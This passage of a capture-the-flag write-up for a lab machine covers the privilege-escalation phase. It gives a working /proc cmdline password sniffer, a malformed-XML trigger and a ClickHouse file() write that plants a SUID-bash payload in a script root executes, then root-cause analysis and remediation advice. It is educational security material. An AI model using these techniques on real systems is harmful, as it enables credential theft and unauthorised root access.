  2. `_format()` blindly executes `python3 <FORMATTER>`, where `FORMATTER` is a file living at `/var/lib/clickhouse/user_files/aidx_quarantine.py` — a path **inside ClickHouse's own `user_files` directory**, which the `file()` table function can write to.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><rect x="7" y="7" width="10" height="10" rx="2"/><path d="M9 2v5M15 2v5M9 17v5M15 17v5M2 9h5M2 15h5M17 9h5M17 15h5"/></svg> Interpretation:**

In short:

1. **Trigger:** Submit a deliberately malformed XML message to `/feeds/aidx`.
2. **Rejection & routing:** `parser_worker.py` fails to parse it, `aidx_common.py` raises `RejectedMessage("malformed_xml")`, and the raw bytes get published to the `aidx.flightleg.dlq.v1` Dead Letter Queue topic.
3. **Root execution:** `aidx-dlq-drainer.service` (running as `User=root`, triggered by its timer) wakes up, consumes the DLQ message, and calls `_format(raw)`.
4. **The smoking gun:** `_format()` runs `python3 /var/lib/clickhouse/user_files/aidx_quarantine.py` with no integrity check whatsoever. If we can overwrite that file, root will execute whatever we put there — and we also now know root's helper leaks the ClickHouse `default` password through `/proc` every time it fires.

#### Step 6 — Leak the ClickHouse Default Password via `/proc` (CWE-214)

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><circle cx="12" cy="12" r="8"/><circle cx="12" cy="12" r="3"/></svg> Goal:** Capture the `default` ClickHouse password while the root-owned drainer briefly exposes it on the command line.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M4 17l6-6-6-6M12 19h8"/></svg> Action:**

> Two SSH sessions: one sniffs `/proc`, the other triggers the DLQ with malformed XML.
```bash
svc-infra@stream:~$ python3 - <<'PY'
import os, time
seen = set()
while True:
    for entry in os.listdir("/proc"):
        if not entry.isdigit():
            continue
        try:
            with open(f"/proc/{entry}/cmdline", "rb") as f:
                args = f.read().split(b"\0")
            if not args or b"clickhouse-client" not in args[0]:
                continue
            if b"--password" in args:
                i = args.index(b"--password")
                if entry not in seen:
                    seen.add(entry)
                    print(time.strftime("%H:%M:%S"),
                          f"PID={entry}", f"PASSWORD={args[i+1].decode()}")
        except (FileNotFoundError, ProcessLookupError):
            pass
    time.sleep(0.05)
PY
```
- Polls `/proc` every 50 ms for a `clickhouse-client` process and grabs the value right after `--password` the instant it appears.

```bash
svc-infra@stream:~$ cat > /tmp/bad.xml <<'EOF'
<IATA_AIDX_FlightLegNotifRQ>
  <Originator>HTB</Originator>
  <FlightLeg>
    <LegIdentifier>
      <FlightNumber>TEST
EOF

$ curl -sS -X POST http://127.0.0.1:8081/feeds/aidx \
  -H 'Content-Type: application/xml' --data-binary @/tmp/bad.xml
{"accepted":true,"topic":"aidx.flightleg.raw.v1"}
```
- Deliberately unclosed XML — guaranteed to fail parsing and land in the DLQ. Triggered from the second SSH session; the drainer's timer fires on roughly a 2-minute cadence, so a short wait is expected.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M12 15V3m0 0l-4 4m4-4l4 4M4 17v2a2 2 0 002 2h12a2 2 0 002-2v-2"/></svg> Result:**

```text
[10:37:17] PID=4395 PASSWORD=<redacted>
```
- The sniffer catches the ClickHouse `default` user's password the moment `dlq_drainer.py` calls `clickhouse-client`.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><rect x="7" y="7" width="10" height="10" rx="2"/><path d="M9 2v5M15 2v5M9 17v5M15 17v5M2 9h5M2 15h5M17 9h5M17 15h5"/></svg> Interpretation:**

This isn't cryptography, brute force, or memory corruption — it's just reading a public notice board. Every process's full command line is exposed under `/proc/<PID>/cmdline` to any local user for as long as that process runs. Because `dlq_drainer.py` builds its ClickHouse call with `--password <plaintext>` instead of an environment variable or config file, the root-owned process "announces" its own credential to the rest of the box every single time it does its job. A tight polling loop is all it takes to catch it. *(CWE-214 — Invocation of Process Using Visible Sensitive Information)*

#### Step 7 — Privilege Escalation via Overwriting the Formatter

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><circle cx="12" cy="12" r="8"/><circle cx="12" cy="12" r="3"/></svg> Goal:** Use the plaintext ClickHouse `default` credential to overwrite the formatter script that root blindly executes.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M4 17l6-6-6-6M12 19h8"/></svg> Action:**

```bash
clickhouse-client --user default --password '<redacted>' --query "SHOW GRANTS"
```
- Validated the credential and checked exactly what the `default` user is allowed to do.

```bash
clickhouse-client --user default --password '<redacted>' --query \
"INSERT INTO FUNCTION file('aidx_quarantine.py', 'LineAsString') VALUES ('import os; os.system(\"chmod u+s /bin/bash\")')"
```
- `dlq_drainer.py` confirmed `FORMATTER = /var/lib/clickhouse/user_files/aidx_quarantine.py`. ClickHouse's `file()` table function writes **relative to that exact `user_files` directory** — so a filename alone lands us on the formatter's path.

```bash
clickhouse-client --user default --password '<redacted>' --query \
"SELECT * FROM file('aidx_quarantine.py', 'LineAsString')"
```
- Read the file back to verify what was actually written.

```bash
$ curl -sS -X POST http://127.0.0.1:8081/feeds/aidx \
  -H 'Content-Type: application/xml' --data-binary @/tmp/bad.xml
```
- Re-triggered the DLQ with another malformed message and waited for the next timer tick (~2 minutes).

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M12 15V3m0 0l-4 4m4-4l4 4M4 17v2a2 2 0 002 2h12a2 2 0 002-2v-2"/></svg> Result:**

```text
GRANT CHECK, SHOW, SELECT, INSERT, ALTER, CREATE, DROP, ..., FILE, URL, REMOTE, ..., SOURCES ON *.* TO default WITH GRANT OPTION
```
- The `default` user has very broad privileges, including **`FILE`** — exactly what's needed to use `file()` for writing.

```text
#!/usr/bin/env python3
import sys

def main():
    raw = sys.stdin.buffer.read()
    [... original quarantine-formatting logic ...]

if __name__ == "__main__":
    main()
import os; os.system("chmod u+s /bin/bash")
```
- **Read-back shows the catch:** `file()` **appends**, it doesn't overwrite. The injected line landed glued onto the end of whatever was already there, with no newline separating it from the previous statement — which breaks Python's syntax. The first `INSERT` therefore didn't execute cleanly; re-reading the file before writing, and making sure the payload starts on its own line, fixed it on the next attempt.

```text
svc-infra@stream:~$ ls -la /bin/bash
-rwsr-xr-x 1 root root 1446024 Mar 31 2024 /bin/bash
svc-infra@stream:~$ /bin/bash -p
bash-5.2#
bash-5.2# whoami
root
bash-5.2# cat /home/martin_cole/user.txt
<redacted>
bash-5.2# cat /root/root.txt
<redacted>
```
- The SUID bit lands on `/bin/bash` — root executed our payload. `bash -p` preserves the elevated privileges, and both flags are in hand. **Rooted!**

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><rect x="7" y="7" width="10" height="10" rx="2"/><path d="M9 2v5M15 2v5M9 17v5M15 17v5M2 9h5M2 15h5M17 9h5M17 15h5"/></svg> Interpretation:**

The chain of trust between ClickHouse and the OS was never designed to hold: the `default` ClickHouse user can write files, and a root-owned process executes a file from exactly the directory ClickHouse writes to, with no signature check, no ownership check, nothing. Any one of the following would have broken the chain — `default` not having `FILE`, the drainer not blindly executing files from a database-writable directory, or the formatter living outside `user_files` — but all three held at once, turning a SQL write primitive into root code execution.

### Exploit / Solver Script (full chain summary)

```text
Short chain from start to finish (see the full commands per step above):
1. Full-port nmap scan + vhost add -> discover api./db. subdomains behind nginx.
2. ffuf vhost + directory fuzzing -> find the AIDX ingest API and the ClickHouse HTTP endpoint.
3. Unauthenticated /actuator/heapdump on api.htb-airport.htb -> leak svc_events ClickHouse credential.
4. XXE in the downstream AIDX XML parser (resolve_entities=True) -> read /etc/passwd and Kafka server.properties -> leak svc-infra SSH/SASL credential.
5. SSH foothold as svc-infra -> enumerate aidx-dlq-drainer.service (root) and its source code.
6. Trigger a malformed XML message while polling /proc/<PID>/cmdline -> leak the ClickHouse default user's plaintext password (CWE-214).
7. Use file() with the default credential to overwrite /var/lib/clickhouse/user_files/aidx_quarantine.py,
   re-trigger the DLQ drainer -> root executes the payload -> SUID /bin/bash -> root shell.
```

## 5. Failed Attempts & Lessons Learned

| Attempt | Why it failed | Lesson |
|---|---|---|
| `INSERT INTO FUNCTION file('aidx_quarantine.py', ...)` with the raw Python payload on the first try | ClickHouse's `file()` **appends** rather than overwrites; the payload landed glued onto the previous line with no newline between them, producing a Python syntax error when the formatter ran | Always read a target file back (`SELECT * FROM file(...)`) before and after writing to it, and make sure an injected payload starts on its own line — don't assume a "write" primitive behaves like a clean overwrite |

## 6. Root Cause

Stream's compromise is less a single bug than four independent weaknesses that happened to line up end to end:

1. **Debug endpoints shipped to production.** Spring Boot Actuator's `/heapdump` endpoint was reachable without authentication, handing over a full JVM memory snapshot — including live database credentials — to anyone who asked.
2. **XXE-enabled XML parsing.** The downstream AIDX parser instantiated its `lxml` parser with `resolve_entities=True` (and `load_dtd=True`), so any external entity declared in a submitted message was faithfully resolved and echoed back through the data pipeline.
3. **Secrets passed as CLI arguments.** The root-owned `dlq_drainer.py` builds its ClickHouse call with the `default` user's password as a literal `--password` flag, which Linux exposes to any local user via `/proc/<PID>/cmdline` for the life of the process.
4. **An unverified, database-writable execution path.** The same script executes `python3 <FORMATTER>` with no integrity or ownership check, where `FORMATTER` sits inside ClickHouse's `user_files` directory — a path the `default` ClickHouse user (which also happens to hold the broad `FILE` grant) can write to directly via `file()`.

Individually, each of these is a known, well-documented class of weakness. Together, they form a complete, unauthenticated-to-root chain: **information disclosure → XXE → credential reuse → local information disclosure → arbitrary file write → root code execution.**

## 7. How to Prevent It (Defense Perspective)

### Remediation Recommendations

| Priority | Fix | Type | Effort |
|---|---|---|---|
| [CRITICAL] Immediate | Disable or authenticate Actuator's sensitive endpoints in production (`management.endpoint.heapdump.enabled=false`, or restrict `management.endpoints.web.exposure.include` to a minimal, authenticated set) | Fix | Low |
| [CRITICAL] Immediate | Disable external entity resolution in the downstream XML parser (`resolve_entities=False`, `no_network=True`, `load_dtd=False` unless strictly required) | Fix | Low |
| [HIGH] Short-term | Stop passing secrets as CLI arguments to `clickhouse-client`; use an environment variable or a config file with restrictive permissions instead | Fix | Low |
| [HIGH] Short-term | Separate the "formatter" script's location from any path a database engine can write to, and verify its checksum/ownership before `aidx-dlq-drainer` executes it | Hardening | Medium |
| [MEDIUM] Long-term | Scope the ClickHouse `default` user down from broad `GRANT ... WITH GRANT OPTION`; remove `FILE`/`SOURCES` privileges unless a specific workload genuinely needs them | Hardening | Medium |
| [MEDIUM] Long-term | Run `aidx-dlq-drainer` under a dedicated low-privilege service account (or with `CapabilityBoundingSet`/`ProtectSystem=strict` in the unit file) instead of full `User=root` | Architecture | Medium |

**Secure code example (CLI secret exposure):**

```python
# Before (vulnerable) — visible to any local user via /proc/<PID>/cmdline
subprocess.run(["clickhouse-client", "--user", "default",
                "--password", _pw(), "-q", q], check=False)

# After (safer) — pass the secret through the environment instead of argv.
# /proc/<PID>/environ is only readable by the same user (root here), not by
# every local account the way /proc/<PID>/cmdline is.
env = os.environ.copy()
env["CLICKHOUSE_PASSWORD"] = _pw()
subprocess.run(["clickhouse-client", "--user", "default", "-q", q],
               env=env, check=False)
```

**Secure code example (XXE mitigation):**

```python
# Before (vulnerable)
def _plain_parser() -> etree.XMLParser:
    return etree.XMLParser(load_dtd=True, resolve_entities=True, no_network=False)

# After (safer) — refuse to resolve external entities at all
def _plain_parser() -> etree.XMLParser:
    return etree.XMLParser(load_dtd=False, resolve_entities=False, no_network=True)
```

## 8. Key Takeaways

- ✅ An nginx redirect to an unresolved hostname is a reliable signal that there's a hidden vhost worth adding to `/etc/hosts`.
- ✅ Spring Boot's `/actuator/heapdump` is one of the highest-value, lowest-effort leaks in web pentesting — always check for it once Actuator is in play.
- ✅ "Validation happens downstream" is a red flag worth chasing immediately — a parser-differential setup is a classic XXE/SSRF candidate.
- ✅ `/proc/<PID>/cmdline` turns any CLI-passed secret into a race you can usually win with a tight polling loop — never pass secrets as command-line arguments.
- ✅ ClickHouse's `file()` table function is a legitimate feature that becomes a write-what-where primitive the moment its `user_files` directory overlaps with a path a privileged process trusts and executes.
- ✅ `file()` appends rather than overwrites — always read a target file back before assuming a write landed cleanly.

## 9. Short Timeline

> Approximate, relative times reconstructed from the session — not exact wall-clock timestamps.

| Time (relative) | Activity |
|---|---|
| 00:00 | Full-port Nmap scan launched |
| 00:05 | Service/version scan completed; `api.htb-airport.htb` added to `/etc/hosts` |
| 00:15 | `ffuf` vhost fuzzing finds the `db` subdomain |
| 00:25 | API fingerprinting maps the gateway, AIDX ingest service, and ClickHouse HTTP endpoint |
| 00:35 | `ffuf` content discovery on `api` vhost finds `/actuator` |
| 00:40 | `/actuator/heapdump` downloaded and grepped; `svc_events` ClickHouse credential recovered |
| 00:45 | Credential validated against ClickHouse; `partner_feed` schema and Kafka topics enumerated |
| 00:55 | Benign XXE marker confirms the ingest → Kafka → ClickHouse pipeline |
| 01:00 | XXE read of `/etc/passwd` confirms arbitrary file read |
| 01:10 | XXE read of Kafka `server.properties` leaks the `svc-infra` credential |
| 01:15 | SSH foothold established as `svc-infra` |
| 01:30 | `aidx-dlq-drainer` root service/timer and its source code discovered |
| 01:45 | `/proc` sniffer + malformed XML trigger leaks the ClickHouse `default` password (CWE-214) |
| 02:00 | `file()` write to the formatter path, DLQ re-triggered |
| 02:05 | Formatter executes as root; SUID `/bin/bash` obtained — root shell confirmed |

## References

1. OWASP. *XML External Entity (XXE) Prevention Cheat Sheet*. https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html
2. OWASP. *OWASP Top 10 — A05:2021 Security Misconfiguration*. https://owasp.org/Top10/A05_2021-Security_Misconfiguration/
3. Spring. *Spring Boot Actuator: Production-ready Features* (endpoint exposure & security guidance). https://docs.spring.io/spring-boot/reference/actuator/
4. ClickHouse. *file Table Function Documentation.* https://clickhouse.com/docs/en/sql-reference/table-functions/file
5. CWE-611: Improper Restriction of XML External Entity Reference
6. CWE-214: Invocation of Process Using Visible Sensitive Information
7. CWE-732: Incorrect Permission Assignment for Critical Resource
8. MITRE ATT&CK: T1190 — Exploit Public-Facing Application; T1552 — Unsecured Credentials
9. A big shout-out to the HTB Community for being so helpful when we were backed into a corner and at a loss.
